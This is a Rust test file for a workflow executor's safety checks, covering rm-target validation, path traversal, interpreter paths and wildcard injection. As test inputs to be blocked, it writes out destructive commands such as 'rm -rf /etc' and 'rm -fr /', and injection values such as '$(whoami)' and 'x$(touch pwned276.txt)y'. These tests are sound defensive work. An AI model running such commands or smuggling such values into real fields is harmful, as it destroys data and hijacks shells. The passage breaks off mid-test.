fn workdir_safety_allows_trap_cleanup_with_relative_target() {
    let workdir = Path::new("/data/run");
    // The issue's exact repro: $D is relative, so the deletion is inside the
    // workdir by construction — the stray closing apostrophe from the trap
    // string must not block it.
    assert!(
        validate_shell_safety_in_workdir("trap 'rm -rf \"$D\"' EXIT", workdir).is_ok(),
        "trap cleanup with relative target must be allowed"
    );
    // The bare rm inside the trap string parses to the same segment
    // (`"$D"' EXIT`) whether or not the `trap` prefix is present.
    assert!(
        validate_shell_safety_in_workdir("rm -rf \"$D\"' EXIT", workdir).is_ok(),
        "the stray-apostrophe segment shape stays allowed for relative targets"
    );
    assert!(
        validate_shell_safety_in_workdir(
            "D=results/tmp; trap 'rm -rf \"$D\"' EXIT; mkdir -p $D",
            workdir
        )
        .is_ok(),
        "full trap-cleanup pipeline with relative target stays allowed"
    );
    // Compare: without the trap wrapper, the same deletion already parses.
    assert!(
        validate_shell_safety_in_workdir("rm -rf \"$D\"", workdir).is_ok(),
        "the bare quoted form stays allowed (parity with pre-#637 behavior)"
    );
}

#[test]
fn workdir_safety_still_blocks_trap_cleanup_outside_workdir() {
    let workdir = Path::new("/data/run");
    // The repair only forgives the quote artifact; the target check still
    // runs on what remains. EXIT lands as a harmless extra relative operand,
    // but /etc is an absolute outside-workdir deletion and must block.
    assert!(
        validate_shell_safety_in_workdir("trap 'rm -rf /etc' EXIT", workdir).is_err(),
        "trap cleanup deleting outside the workdir must stay blocked"
    );
    assert!(
        validate_shell_safety_in_workdir("trap 'rm -rf \"$D\" /etc' EXIT", workdir).is_err(),
        "mixed trap operands: the outside-workdir one must block"
    );
    // An absolute "signal word" is invalid shell and also reads as an
    // absolute operand — fail closed rather than silently ignore it.
    assert!(
        validate_shell_safety_in_workdir("trap 'rm -rf \"$D\"' /etc", workdir).is_err(),
        "absolute trailing token after the operand must stay blocked"
    );
}

#[test]
fn workdir_safety_still_fails_closed_on_non_trap_unbalanced_quotes() {
    let workdir = Path::new("/data/run");
    // Only the exact single-trailing-quote shapes (apostrophe per #637,
    // double quote per #1603) are repaired. Everything else with odd quote
    // parity keeps failing closed.
    assert!(
        validate_shell_safety_in_workdir("rm -rf \"/data/run/a", workdir).is_err(),
        "unbalanced double quote must still fail closed"
    );
    assert!(
        validate_shell_safety_in_workdir("rm -rf '/data/run/a /etc", workdir).is_err(),
        "apostrophe mid-token is not the trap artifact — fail closed"
    );
    assert!(
        validate_shell_safety_in_workdir("rm -rf '/data/run/a x' y' /etc", workdir).is_err(),
        "two trailing-apostrophe tokens is not the trap artifact — fail closed"
    );
    // #1603 symmetric repair: `trap "rm -rf '$D'" EXIT` now parses — the
    // outer double-quoted trap string's one trailing double quote is
    // repaired, leaving the relative mixed-quote operand `'$D'`. The bare
    // variable is trusted as relative by the parser's existing convention
    // (matching #637's wording/behavior). Deliberate broadening, matching
    // #637's single-quoted trap support.
    assert!(
        validate_shell_safety_in_workdir("trap \"rm -rf '$D'\" EXIT", workdir).is_ok(),
        "relative mixed-quote trap cleanup must be allowed after #1603 repair"
    );
    // Still fail closed: two tokens ending in `"` is not the single trap
    // artifact (the repair requires exactly one such token).
    assert!(
        validate_shell_safety_in_workdir("rm -rf \"$D\" x\"", workdir).is_err(),
        "two trailing-double-quote tokens is not the trap artifact — fail closed"
    );
    // A stray apostrophe with an unbalanced double quote has BOTH quote
    // kinds odd — neither repair applies, so it keeps failing closed.
    assert!(
        validate_shell_safety_in_workdir("rm -rf \"$D' EXIT", workdir).is_err(),
        "unbalanced double quote + stray apostrophe must fail closed"
    );
}

// ---------------------------------------------------------------------------
// validate_shell_safety_in_workdir — issue #1603: the symmetric
// double-quoted trap cleanup `trap "rm -rf $SCRATCH" EXIT` leaves one
// trailing `"` on the last captured operand, tripping the parity reject even
// though the rm operands are balanced. That single-trailing-quote artifact is
// repaired; the target check still runs on the remaining operands and every
// other unbalanced shape keeps failing closed.
// ---------------------------------------------------------------------------

#[test]
fn workdir_safety_allows_double_quoted_trap_cleanup_with_relative_target() {
    let workdir = Path::new("/data/run");
    for cmd in [
        "trap \"rm -rf $SCRATCH\" EXIT",
        "trap \"rm -rf ${SCRATCH}\" EXIT",
        "SCRATCH=results/tmp; trap \"rm -rf $SCRATCH\" EXIT; mkdir -p $SCRATCH",
    ] {
        assert!(
            validate_shell_safety_in_workdir(cmd, workdir).is_ok(),
            "double-quoted trap cleanup with a relative target must be allowed: {cmd}"
        );
    }
    // The bare segment shape parses to the same operands without the trap
    // prefix.
    assert!(
        validate_shell_safety_in_workdir("rm -rf $SCRATCH\" EXIT", workdir).is_ok(),
        "the trailing-double-quote segment shape stays allowed for relative targets"
    );
}

#[test]
fn workdir_safety_still_blocks_double_quoted_trap_cleanup_outside_workdir() {
    let workdir = Path::new("/data/run");
    assert!(
        validate_shell_safety_in_workdir("trap \"rm -rf /etc\" EXIT", workdir).is_err(),
        "double-quoted trap deleting /etc must stay blocked"
    );
    assert!(
        validate_shell_safety_in_workdir("trap \"rm -rf $SCRATCH /etc\" EXIT", workdir).is_err(),
        "mixed double-quoted trap operands: the outside-workdir one must block"
    );
}

#[test]
fn workdir_safety_double_quoted_trap_repair_stays_fail_closed_on_other_shapes() {
    let workdir = Path::new("/data/run");
    // Odd double quotes with no trailing-quote token: nothing to repair.
    assert!(
        validate_shell_safety_in_workdir("rm -rf \"/data/run/a", workdir).is_err(),
        "leading-only unbalanced double quote must stay blocked"
    );
    // Both quote kinds odd: neither the apostrophe nor the double-quote
    // repair applies.
    assert!(
        validate_shell_safety_in_workdir("rm -rf \"$D' EXIT", workdir).is_err(),
        "both quote kinds odd must stay blocked"
    );
    // Two tokens ending in `"` is ambiguous, not the single trap artifact.
    assert!(
        validate_shell_safety_in_workdir("rm -rf \"$D\" x\"", workdir).is_err(),
        "two trailing-double-quote tokens must stay blocked"
    );
    // Mid-token quote survives balanced-pair stripping and still fails.
    assert!(
        validate_shell_safety_in_workdir("rm -rf \"/data/run/a\"b", workdir).is_err(),
        "interior double quote must stay blocked"
    );
    // A lone quote token is never a repairable trap artifact: erasing it
    // would leave an empty operand list and silently pass (issue #1603
    // review).
    assert!(
        validate_shell_safety_in_workdir("rm -rf \"", workdir).is_err(),
        "a lone double-quote token must fail closed"
    );
    assert!(
        validate_shell_safety_in_workdir("rm -rf '", workdir).is_err(),
        "a lone apostrophe token must fail closed"
    );
}

#[test]
fn workdir_safety_trap_case_error_message_names_the_quote_artifact() {
    // The old message ("remove quotes from rm operands") read like a verdict
    // on the operand; the rewritten suggestion names the trap interaction so
    // users can recognize the idiom (#637's misleading-error aspect). The
    // shape below cannot be repaired (double quotes are also unbalanced), so
    // it exercises the fail-closed branch that carries the new message.
    let err = validate_shell_safety_in_workdir("rm -rf \"$D' EXIT", Path::new("/data/run"))
        .expect_err("odd double quotes + stray apostrophe stay blocked");
    let text = err.suggestion().unwrap_or_default();
    assert!(
        text.contains("stray apostrophe"),
        "error should name the stray-apostrophe trap artifact, got: {text}"
    );
    assert!(
        text.contains("double quote"),
        "error should also name the symmetric double-quote trap artifact, got: {text}"
    );
}

#[test]
fn workdir_safety_analyzes_each_rm_invocation_in_a_pipeline() {
    let workdir = Path::new("/data/run");
    assert!(
        validate_shell_safety_in_workdir("rm -rf /data/run/x && rm -rf /etc", workdir).is_err(),
        "a later rm invocation outside the workdir must block the command"
    );
    assert!(
        validate_shell_safety_in_workdir("rm -rf /data/run/x ; rm -rf /data/run/y", workdir)
            .is_ok(),
        "all invocations inside the workdir stay allowed"
    );
}

#[test]
fn base_safety_blocks_exotic_recursive_flag_spellings() {
    // The no-workdir variant (workflow load/lint) must catch the same
    // spellings so `rm -fr /` is never allowed anywhere.
    assert!(
        validate_shell_safety("rm -fr /").is_err(),
        "base validator must block rm -fr /"
    );
    assert!(
        validate_shell_safety("rm --recursive ~").is_err(),
        "base validator must block rm --recursive ~"
    );
}

// ---------------------------------------------------------------------------
// validate_shell_safety_in_workdir — subshell-closing paren boundary: the
// standard tmpdir cleanup `( ... && rm -rf "$tmpdir") 2> log` must parse —
// `)` is a shell reserved word that terminates the command, so it can never
// be part of an rm operand and the segment regex must stop there instead of
// swallowing the paren + redirect target and failing closed.
// ---------------------------------------------------------------------------

#[test]
fn workdir_safety_allows_subshell_cleanup_with_trailing_paren() {
    // The exact shape that aborted oxo-flow-varlociraptor's
    // get_known_variants: quoted tmpdir operand followed by the subshell's
    // closing paren and a redirect.
    let workdir = Path::new("/data/run");
    assert!(
        validate_shell_safety_in_workdir(
            "(mkdir -p $D && build && rm -rf \"$D\") 2> logs/x.log",
            workdir
        )
        .is_ok(),
        "subshell cleanup ( ... && rm -rf \"$tmpdir\") 2> log must be allowed"
    );
    // Paren boundary alone (no redirect) also parses.
    assert!(
        validate_shell_safety_in_workdir("(x && rm -rf /data/run/y)", workdir).is_ok(),
        "subshell close directly after the operand must parse"
    );
    // The segment must now END at the paren: the redirect target that used
    // to be swallowed no longer reaches the operand list.
    assert!(
        validate_shell_safety_in_workdir("(rm -rf /data/run/x) 2> /etc/never-written", workdir)
            .is_ok(),
        "redirect after subshell close is not an rm operand"
    );
}

#[test]
fn workdir_safety_still_blocks_outside_target_before_subshell_close() {
    let workdir = Path::new("/data/run");
    assert!(
        validate_shell_safety_in_workdir("(x && rm -rf /etc) 2> logs/x.log", workdir).is_err(),
        "paren boundary must not weaken the outside-workdir check"
    );
    assert!(
        validate_shell_safety_in_workdir("(rm -rf /data/run/x /etc)", workdir).is_err(),
        "multi-operand with outside target stays blocked"
    );
}

// ---------------------------------------------------------------------------
// sanitize_shell_command tests
// ---------------------------------------------------------------------------

#[test]
fn sanitize_shell_command_detects_command_substitution() {
    let warnings = sanitize_shell_command("echo $(whoami)");
    assert!(
        warnings
            .iter()
            .any(|w| w.contains("Command substitution detected")),
        "should warn on $()"
    );
}

#[test]
fn sanitize_shell_command_detects_backtick() {
    let warnings = sanitize_shell_command("echo `whoami`");
    assert!(
        warnings
            .iter()
            .any(|w| w.contains("Backtick command substitution detected")),
        "should warn on backticks"
    );
}

#[test]
fn sanitize_shell_command_detects_dev_redirect() {
    let warnings = sanitize_shell_command("echo test >/dev/null");
    assert!(
        warnings
            .iter()
            .any(|w| w.contains("Redirect to /dev/ detected")),
        "should warn on >/dev/ redirect"
    );
}

#[test]
fn sanitize_shell_command_detects_eval() {
    let warnings = sanitize_shell_command("eval echo hello");
    assert!(
        warnings.iter().any(|w| w.contains("eval usage detected")),
        "should warn on eval"
    );
}

// Issue #433: the warning must be self-explanatory — it states the rule
// still runs (non-blocking) and why the pattern is flagged at all.
#[test]
fn sanitize_shell_command_warning_is_self_explanatory() {
    let warnings = sanitize_shell_command("echo $(whoami)");
    assert!(!warnings.is_empty());
    for w in &warnings {
        assert!(
            w.contains("the rule will run"),
            "warning should state it is non-blocking: {w}"
        );
        assert!(
            w.contains("verify it is intentional"),
            "warning should tell the operator what to do: {w}"
        );
    }
}

#[test]
fn sanitize_shell_command_no_false_positives_simple_cmd() {
    let warnings = sanitize_shell_command("echo hello world");
    assert!(
        warnings.is_empty(),
        "should not warn on simple commands: {:?}",
        warnings
    );
}

#[test]
fn sanitize_shell_command_no_false_positives_bioinformatics() {
    let warnings = sanitize_shell_command("bwa mem ref.fa reads.fq > out.sam");
    assert!(
        warnings.is_empty(),
        "should not warn on bioinformatics commands: {:?}",
        warnings
    );
}

// ---------------------------------------------------------------------------
// validate_path_safety tests
// ---------------------------------------------------------------------------

#[test]
fn validate_path_safety_allows_relative_path() {
    let workdir = std::path::Path::new("/tmp/test-workflow");
    validate_path_safety(workdir, "results/output.txt").unwrap();
}

#[test]
fn validate_path_safety_allows_absolute_path_in_workdir() {
    let workdir = std::path::Path::new("/tmp/test-workflow");
    validate_path_safety(workdir, "/tmp/test-workflow/results/output.txt").unwrap();
}

#[test]
fn validate_path_safety_blocks_absolute_path_outside_workdir() {
    let workdir = std::path::Path::new("/tmp/test-workflow");
    let result = validate_path_safety(workdir, "/etc/passwd");
    assert!(
        result.is_err(),
        "should block absolute path outside workdir"
    );
}

#[test]
fn validate_path_safety_blocks_traversal() {
    let workdir = std::path::Path::new("/tmp/test-workflow");
    let result = validate_path_safety(workdir, "../escape/passwd");
    assert!(result.is_err(), "should block path traversal via '..'");
}

#[test]
fn validate_path_safety_allows_output_without_traversal() {
    let workdir = std::path::Path::new("/tmp/test-workflow");
    validate_path_safety(workdir, "results/{sample}_output.txt").unwrap();
}

// ---------------------------------------------------------------------------
// validate_interpreter_path tests
// ---------------------------------------------------------------------------

#[test]
fn validate_interpreter_path_allows_simple_name() {
    validate_interpreter_path("python3").unwrap();
}

#[test]
fn validate_interpreter_path_allows_safe_absolute_path() {
    validate_interpreter_path("/usr/bin/python3").unwrap();
}

#[test]
fn validate_interpreter_path_blocks_unsafe_absolute_path() {
    let result = validate_interpreter_path("/tmp/evil/python");
    assert!(
        result.is_err(),
        "should block absolute path not in safe directories"
    );
}

#[test]
fn validate_interpreter_path_blocks_traversal() {
    let result = validate_interpreter_path("../etc/shell");
    assert!(
        result.is_err(),
        "should block interpreter path with traversal"
    );
}

#[test]
fn validate_interpreter_path_allows_home_path() {
    validate_interpreter_path("/home/user/bin/python3").unwrap();
}

#[test]
fn validate_interpreter_path_allows_opt_path() {
    validate_interpreter_path("/opt/conda/bin/python3").unwrap();
}

#[test]
fn validate_interpreter_path_allows_bin_path() {
    validate_interpreter_path("/bin/bash").unwrap();
}

#[test]
fn validate_interpreter_path_blocks_prefix_lookalike() {
    // `starts_with("/home")` would admit this; the check must be
    // anchored on directory boundaries (#989 finding 3).
    let result = validate_interpreter_path("/home_evil/evil_python");
    assert!(
        result.is_err(),
        "should block path whose prefix merely resembles a safe directory"
    );
    let result = validate_interpreter_path("/opt_bad/bin/python");
    assert!(result.is_err(), "should block /opt_bad prefix lookalike");
}

#[test]
fn validate_interpreter_path_blocks_relative_path() {
    // A relative path with a separator resolves against the rule's
    // workdir — not a trusted location.
    let result = validate_interpreter_path("./evil/python");
    assert!(result.is_err(), "should block relative ./ path");
    let result = validate_interpreter_path("bin/evil");
    assert!(result.is_err(), "should block relative bin/ path");
}

#[test]
fn validate_interpreter_path_blocks_windows_path() {
    let result = validate_interpreter_path("C:\\Python312\\python.exe");
    assert!(result.is_err(), "should block Windows drive-letter path");
}

#[test]
fn detect_interpreter_surfaces_rejected_override() {
    let result = detect_interpreter("run.py", Some("/tmp/evil/python"), &HashMap::new());
    assert!(
        result.is_err(),
        "a rejected interpreter override must be an error, not a silent fallback"
    );
    let err = result.unwrap_err().to_string();
    assert!(
        err.contains("not in safe directories"),
        "error should carry the security reason, got: {err}"
    );
}

#[test]
fn build_execution_command_fails_on_rejected_interpreter() {
    let rule = RuleBuilder::new("bad_interp")
        .script("run.py")
        .interpreter("/tmp/evil/python")
        .output(vec!["out.txt".to_string()])
        .build();
    let result = build_execution_command(&rule, &HashMap::new(), &HashMap::new(), TEST_LIMITS);
    assert!(
        result.is_err(),
        "rule with rejected interpreter override must fail command construction"
    );
    let err = result.unwrap_err().to_string();
    assert!(
        err.contains("not in safe directories"),
        "error should carry the security reason, got: {err}"
    );
}

#[test]
fn build_execution_command_accepts_safe_interpreter() {
    let rule = RuleBuilder::new("good_interp")
        .script("run.py")
        .interpreter("python3")
        .output(vec!["out.txt".to_string()])
        .build();
    let cmd = build_execution_command(&rule, &HashMap::new(), &HashMap::new(), TEST_LIMITS)
        .expect("bare interpreter name is allowed and must not fail")
        .expect("script rule renders a command");
    assert!(
        cmd.contains("python3"),
        "declared interpreter should appear in the command, got: {cmd}"
    );
}

// ---------------------------------------------------------------------------
// Additional wildcard injection tests
// ---------------------------------------------------------------------------

#[test]
fn validate_wildcard_injection_skips_config_keys_trusted_from_workflow_text() {
    let mut values = HashMap::<String, String>::new();
    values.insert("config.sample_name".to_string(), "$(whoami)".to_string());
    values.insert("sample".to_string(), "SAMPLE_01".to_string());
    // Config-prefixed keys authored in .oxoflow are trusted workflow text;
    // CLI/API overrides are denied earlier, at apply_config_overrides.
    validate_wildcard_injection(&values, &HashMap::new()).unwrap();
}

#[test]
fn validate_wildcard_injection_blocks_pipe_in_value() {
    let mut values = HashMap::<String, String>::new();
    values.insert("sample".to_string(), "SAMPLE_01 | echo hacked".to_string());
    // Issue #203 default charset: unconstrained wildcards reject shell
    // metacharacters outright (previously deferred to the rendered-command
    // scan; now fail fast at the value layer).
    assert!(validate_wildcard_injection(&values, &HashMap::new()).is_err());
}

#[test]
fn validate_wildcard_injection_blocks_backtick_in_value() {
    let mut values = HashMap::<String, String>::new();
    values.insert("sample".to_string(), "`evil`".to_string());
    let result = validate_wildcard_injection(&values, &HashMap::new());
    assert!(result.is_err(), "should block backtick in wildcard values");
}

#[test]
fn validate_wildcard_injection_blocks_subshell_in_value() {
    let mut values = HashMap::<String, String>::new();
    values.insert("sample".to_string(), "$(echo hacked)".to_string());
    let result = validate_wildcard_injection(&values, &HashMap::new());
    assert!(result.is_err(), "should block $() in wildcard values");
}

#[tokio::test]
async fn execute_rule_rejects_substitution_in_baked_instance_value() {
    // Issue #276: per-instance wildcard values (sample names from a
    // samplesheet) are BAKED into the expanded shell at expansion time and
    // never travel in the `config.*` map the value-level guard sees. The
    // rendered-command check must reject the rule before the shell spawns.
    let dir = tempfile::tempdir().unwrap();
    let config = ExecutorConfig {
        workdir: dir.path().to_path_buf(),
        ..Default::default()
    };
    let executor = LocalExecutor::new(config);
    // A rule whose shell was already expanded (as expand_wildcards does):
    // the sample value is spliced into the command text.
    let rule = make_rule("baked", "echo x$(touch pwned276.txt)y > out.txt");
    let mut values = HashMap::new();
    values.insert("sample".to_string(), "x$(touch pwned276.txt)y".to_string());
    let err = executor
        .execute_rule(&rule, &values)
        .await
        .expect_err("injected sample value must fail the rule");
    assert!(
        err.to_string().contains("injection"),
        "error must name the injection: {err}"
    );
    assert!(
        !dir.path().join("pwned276.txt").exists(),
        "the shell must never have run"
    );
}

#[tokio::test]
async fn execute_rule_allows_template_substitution_with_clean_values() {
    // The same floor must NOT veto an author's own `$(date …)` in the shell
    // template when every bound value is clean.
    let dir = tempfile::tempdir().unwrap();
    let config = ExecutorConfig {
        workdir: dir.path().to_path_buf(),
        ..Default::default()
    };
    let executor = LocalExecutor::new(config);
    let rule = make_rule("clean", "echo \"$(date +%Y)\" > out.txt");
    let mut values = HashMap::new();
    values.insert("sample".to_string(), "S1".to_string());
    let record = executor.execute_rule(&rule, &values).await.unwrap();
    assert_eq!(record.status, JobStatus::Success, "{:?}", record.stderr);
}

#[tokio::test]
async fn check_resources_fails_fast_when_group_exceeds_declared_capacity() {
    let config = ExecutorConfig {
        workdir: std::env::temp_dir(),
        resource_groups: HashMap::from([("gpu".to_string(), 1)]),
        ..Default::default()
    };
    let executor = LocalExecutor::new(config);
    let mut rule = make_rule("gpu_job", "echo hi");
    rule.resources.groups = HashMap::from([("gpu".to_string(), 2)]);
    // Requirement (2) exceeds declared capacity (1): must fail immediately
    // instead of waiting forever in the resource-notify loop.
    let err = executor.check_resources(&rule).await.unwrap_err();
    match err {
        crate::OxoFlowError::ResourceGroupExhausted {
            group,
            required,
            available,
            ..
        } => {
            assert_eq!(group, "gpu");
            assert_eq!(required, 2);
            assert_eq!(available, 1);
        }
        other => panic!("expected ResourceGroupExhausted, got {other}"),
    }
}

#[tokio::test]
async fn check_resources_fails_fast_when_group_is_undeclared() {
    let config = ExecutorConfig {
        workdir: std::env::temp_dir(),
        resource_groups: HashMap::new(),
        ..Default::default()
    };
    let executor = LocalExecutor::new(config);
    let mut rule = make_rule("gpu_job", "echo hi");
    rule.resources.groups = HashMap::from([("gpu".to_string(), 1)]);
    // The workflow declares no [resource_groups]: the request can never be
    // satisfied, so it must fail fast with an actionable error.
    let err = executor.check_resources(&rule).await.unwrap_err();
    match err {
        crate::OxoFlowError::ResourceGroupExhausted { available, .. } => {
            assert_eq!(available, 0);
        }
        other => panic!("expected ResourceGroupExhausted, got {other}"),
    }
}

#[tokio::test]
async fn check_resources_clamps_requests_beyond_total_capacity() {
    // A small machine: 4 threads, 3.7GB. A rule asking for more (96 threads,
    // 72G — common in ports that copy upstream HPC labels) must still run:
    // the request is the tool's upper bound, not a scheduling requirement.
    // The pool math itself is covered by the scheduler's ResourcePool tests.
    let config = ExecutorConfig {
        workdir: std::env::temp_dir(),
        max_threads: Some(4),
        max_memory_mb: Some(3723),
        ..Default::default()
    };
    let executor = LocalExecutor::new(config);
    let mut rule = make_rule("star_align", "echo hi");
    rule.resources.threads = 96;
    rule.resources.memory = Some("72G".to_string());

    executor.check_resources(&rule).await.unwrap();
}

#[tokio::test]
async fn force_rules_bypasses_freshness_skip() {
    let workdir = std::env::temp_dir().join(format!("oxo-force-test-{}", std::process::id()));
    let _ = tokio::fs::remove_dir_all(&workdir).await;
    tokio::fs::create_dir_all(&workdir).await.unwrap();

    // Output exists and is newer than the input → the mtime freshness gate
    // would normally skip the rule. force_rules must bypass it (issue #62:
    // checkpoint-invalidated rules must actually re-execute).
    tokio::fs::write(workdir.join("in.txt"), b"input")
        .await
        .unwrap();
    tokio::time::sleep(std::time::Duration::from_millis(100)).await;
    tokio::fs::write(workdir.join("out.txt"), b"stale")
        .await
        .unwrap();

    let mut rule = make_rule("fresh_skip", "echo fresh > {output}");
    rule.input = FilePatterns::List(vec!["in.txt".to_string()]);
    rule.output = FilePatterns::List(vec!["out.txt".to_string()]);

    // Without force: freshness gate skips.
    let executor = LocalExecutor::new(ExecutorConfig {
        workdir: workdir.clone(),
        ..Default::default()
    });
    let record = executor.execute_rule(&rule, &HashMap::new()).await.unwrap();
    assert_eq!(record.status, JobStatus::Skipped);
    assert_eq!(record.skip_reason.as_deref(), Some("outputs up-to-date"));

    // With force_rules: the rule re-executes and rewrites the output.
    let executor = LocalExecutor::new(ExecutorConfig {
        workdir: workdir.clone(),
        force_rules: std::collections::HashSet::from(["fresh_skip".to_string()]),
        ..Default::default()
    });
    let record = executor.execute_rule(&rule, &HashMap::new()).await.unwrap();
    assert_eq!(record.status, JobStatus::Success);
    let content = tokio::fs::read_to_string(workdir.join("out.txt"))
        .await
        .unwrap();
    assert_eq!(content.trim(), "fresh");

    let _ = tokio::fs::remove_dir_all(&workdir).await;
}

#[tokio::test]
async fn stale_running_checkpoint_bypasses_freshness_skip_but_live_running_does_not() {
    // Issue #1630 + review: the scheduler marks every dispatched rule in the
    // live `running` set before the executor runs its freshness gate, so a
    // live running mark must NOT bypass normal up-to-date skipping. A stale
    // SIGKILL `running` mark is converted at load into `interrupted_rules`,
    // and that durable marker (or a crash-leftover with no marker at all for
    // the skip control) drives the real re-execution behavior.
    let dir = tempfile::tempdir().unwrap();
    tokio::fs::write(dir.path().join("in.txt"), b"input")
        .await
        .unwrap();
    tokio::time::sleep(std::time::Duration::from_millis(100)).await;
    tokio::fs::write(dir.path().join("out.txt"), b"partial")
        .await
        .unwrap();

    let mut rule = make_rule("crashed", "echo complete > {output}");
    rule.input = FilePatterns::List(vec!["in.txt".to_string()]);
    rule.output = FilePatterns::List(vec!["out.txt".to_string()]);

    // Control: no interruption evidence — historical crash-leftover skip.
    let control = LocalExecutor::new(ExecutorConfig {
        workdir: dir.path().to_path_buf(),
        ..Default::default()
    });
    let record = control.execute_rule(&rule, &HashMap::new()).await.unwrap();
    assert_eq!(record.status, JobStatus::Skipped);
    assert_eq!(record.skip_reason.as_deref(), Some("outputs up-to-date"));

    // Live dispatch shape: scheduler_loop marks `running` right before the
    // task executes. The up-to-date output must still skip normally and keep
    // its old content (must-fix 1: the earlier bug re-ran every live rule).
    let mut live = CheckpointState::new();
    live.mark_running("crashed");
    let checkpoint = std::sync::Arc::new(tokio::sync::Mutex::new(live));
    let executor = LocalExecutor::new(ExecutorConfig {
        workdir: dir.path().to_path_buf(),
        checkpoint: Some(checkpoint.clone()),
        ..Default::default()
    });
    let record = executor.execute_rule(&rule, &HashMap::new()).await.unwrap();
    assert_eq!(
        record.status,
        JobStatus::Skipped,
        "a live running mark must not bypass the freshness gate"
    );
    assert_eq!(record.skip_reason.as_deref(), Some("outputs up-to-date"));
    assert_eq!(
        tokio::fs::read_to_string(dir.path().join("out.txt"))
            .await
            .unwrap()
            .trim(),
        "partial"
    );

    // Stale running mark converted at checkpoint load: the partial output
    // from the dead run must never pass freshness, so the rule re-executes.
    let mut flushed = CheckpointState::new();
    flushed.mark_running("crashed");
    assert_eq!(
        flushed.take_stale_running_markers(),
        vec!["crashed".to_string()]
    );
    let checkpoint = std::sync::Arc::new(tokio::sync::Mutex::new(flushed));
    let executor = LocalExecutor::new(ExecutorConfig {
        workdir: dir.path().to_path_buf(),
        checkpoint: Some(checkpoint.clone()),
        ..Default::default()
    });
    let record = executor.execute_rule(&rule, &HashMap::new()).await.unwrap();
    assert_eq!(record.status, JobStatus::Success);
    assert_eq!(
        tokio::fs::read_to_string(dir.path().join("out.txt"))
            .await
            .unwrap()
            .trim(),
        "complete"
    );

    // The durable interrupted marker left by checkpoint load behaves the
    // same after `running` has been cleared.
    let mut loaded = CheckpointState::new();
    loaded.mark_interrupted("crashed");
    let checkpoint = std::sync::Arc::new(tokio::sync::Mutex::new(loaded));
    let executor = LocalExecutor::new(ExecutorConfig {
        workdir: dir.path().to_path_buf(),
        checkpoint: Some(checkpoint),
        ..Default::default()
    });
    tokio::fs::write(dir.path().join("out.txt"), b"partial-again")
        .await
        .unwrap();
    let record = executor.execute_rule(&rule, &HashMap::new()).await.unwrap();
    assert_eq!(record.status, JobStatus::Success);
    assert_eq!(
        tokio::fs::read_to_string(dir.path().join("out.txt"))
            .await
            .unwrap()
            .trim(),
        "complete"
    );
}

// ── {log} placeholder (W004 was unwired: `2> {log}` created a literal
//    "{log}" file) ────────────────────────────────────────────────────────

#[test]
fn render_shell_log_placeholder() {
    let rule = Rule {
        name: "test".to_string(),
        output: vec!["out.txt".to_string()].into(),
        shell: None,
        log: Some("logs/run.log".to_string()),
        ..Default::default()
    };
    let result = render_shell_command("echo hi 2> {log}", &rule, &HashMap::new(), TEST_LIMITS);
    assert_eq!(result, "echo hi 2> logs/run.log");
}

#[test]
fn render_shell_log_indexed() {
    let rule = Rule {
        name: "test".to_string(),
        output: vec!["out.txt".to_string()].into(),
        log: Some("logs/run.log".to_string()),
        ..Default::default()
    };
    let result = render_shell_command("echo hi 2> {log[0]}", &rule, &HashMap::new(), TEST_LIMITS);
    assert_eq!(result, "echo hi 2> logs/run.log");
}

#[test]
fn render_shell_log_expands_sample_and_config() {
    let rule = Rule {
        name: "test".to_string(),
        output: vec!["out.txt".to_string()].into(),
        log: Some("logs/{sample}/{config.results_dir}/run.log".to_string()),
        ..Default::default()
    };
    let mut values = HashMap::new();
    values.insert("sample".to_string(), "S1".to_string());
    values.insert("config.results_dir".to_string(), "results".to_string());
    let result = render_shell_command("echo hi 2> {log}", &rule, &values, TEST_LIMITS);
    assert_eq!(result, "echo hi 2> logs/S1/results/run.log");
}

#[test]
fn render_shell_log_absent_keeps_placeholder() {
    let rule = Rule {
        name: "test".to_string(),
        output: vec!["out.txt".to_string()].into(),
        ..Default::default()
    };
    let result = render_shell_command("echo hi 2> {log}", &rule, &HashMap::new(), TEST_LIMITS);
    assert_eq!(result, "echo hi 2> {log}");
}

// ── array config values render space-joined, not as TOML literals ───────

#[test]
fn render_shell_config_array_joins_with_space() {
    let rule = Rule {
        name: "test".to_string(),
        output: vec!["out.txt".to_string()].into(),
        ..Default::default()
    };
    let mut values = HashMap::new();
    // The CLI stringifies TOML arrays exactly in this TOML-literal form.
    values.insert(
        "config.files".to_string(),
        "[\"a.fa\", \"b.fa\"]".to_string(),
    );
    let result = render_shell_command(
        "cat {config.files} > {output[0]}",
        &rule,
        &values,
        TEST_LIMITS,
    );
    assert_eq!(result, "cat a.fa b.fa > out.txt");
}

#[test]
fn render_shell_config_array_non_string_elements() {
    let rule = Rule {
        name: "test".to_string(),
        output: vec!["out.txt".to_string()].into(),
        ..Default::default()
    };
    let mut values = HashMap::new();
    values.insert("config.ids".to_string(), "[1, 2]".to_string());
    let result = render_shell_command("echo {config.ids}", &rule, &values, TEST_LIMITS);
    assert_eq!(result, "echo 1 2");
}

#[test]
fn render_shell_config_scalar_unchanged() {
    let rule = Rule {
        name: "test".to_string(),
        output: vec!["out.txt".to_string()].into(),
        ..Default::default()
    };
    let mut values = HashMap::new();
    // Scalars — including strings that happen to look like TOML — pass
    // through untouched (only array literals join).
    values.insert("config.reference".to_string(), "/data/ref.fa".to_string());
    values.insert("config.mode".to_string(), "1".to_string());
    let result = render_shell_command(
        "bwa mem {config.reference} {config.mode}",
        &rule,
        &values,
        TEST_LIMITS,
    );
    assert_eq!(result, "bwa mem /data/ref.fa 1");
}

// ── executor creates the log file's parent directory ────────────────────

#[tokio::test]
async fn execute_creates_log_parent_dir() {
    let workdir = std::env::temp_dir().join(format!("oxo-logdir-test-{}", std::process::id()));
    let _ = tokio::fs::remove_dir_all(&workdir).await;
    let config = ExecutorConfig {
        max_jobs: 1,
        dry_run: false,
        workdir: workdir.clone(),
        keep_going: false,
        retry_count: 0,
        ..Default::default()
    };
    let executor = LocalExecutor::new(config);
    let rule = Rule {
        name: "log_dir_test".to_string(),
        input: vec![].into(),
        output: vec!["out/result.txt".to_string()].into(),
        shell: Some("echo done > {output[0]} 2> {log}".to_string()),
        log: Some("logs/sub/run.log".to_string()),
        ..Default::default()
    };
    let record = executor.execute_rule(&rule, &HashMap::new()).await.unwrap();
    assert_eq!(record.status, JobStatus::Success);
    assert!(
        workdir.join("logs/sub/run.log").exists(),
        "log file should have been created"
    );
    let _ = tokio::fs::remove_dir_all(&workdir).await;
}

// ── bash -c executor ────────────────────────────────────────────────────

#[tokio::test]
async fn retry_attempts_accumulate_output() {
    // #526: a retry must not erase the previous attempt's captured output —
